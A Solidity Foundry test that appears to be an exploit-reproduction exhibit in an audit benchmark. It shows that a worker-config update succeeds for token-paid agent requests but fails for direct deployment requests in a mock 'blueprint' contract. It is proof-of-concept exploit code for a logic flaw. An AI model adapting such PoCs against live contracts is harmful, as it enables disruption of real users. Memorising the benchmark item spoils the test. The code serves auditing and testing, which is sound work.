// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L09_r1 is ExhibitHarness {
    address private constant USER = address(0xB0B);
    address private constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 private constant CREATE_COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        mockToken.mint(USER, CREATE_COST * 10);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createTokenAgent(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createAgentWithToken(pid, "proposal", WORKER, "server", address(mockToken));
    }

    function _createDirectRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function _pickup(bytes32 pid, bytes32 req) private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        bytes32 pid1 = keccak256("token-agent-project");
        bytes32 req1 = _createTokenAgent(pid1);

        bytes memory update1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid1,
            req1,
            "config-token"
        );

        vm.prank(USER);
        bool okBefore = _probe("updateConfig", address(blueprint), update1);
        assertTrue(okBefore, "token-paid path update failed");

        bytes32 pid2 = keccak256("direct-request-project");
        bytes32 req2 = _createDirectRequest(pid2);
        _pickup(pid2, req2);

        bytes memory update2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid2,
            req2,
            "config-direct"
        );

        vm.prank(USER);
        bool okAfter = _probe("updateConfig", address(blueprint), update2);
        assertFalse(okAfter, "operation still works");
    }
}
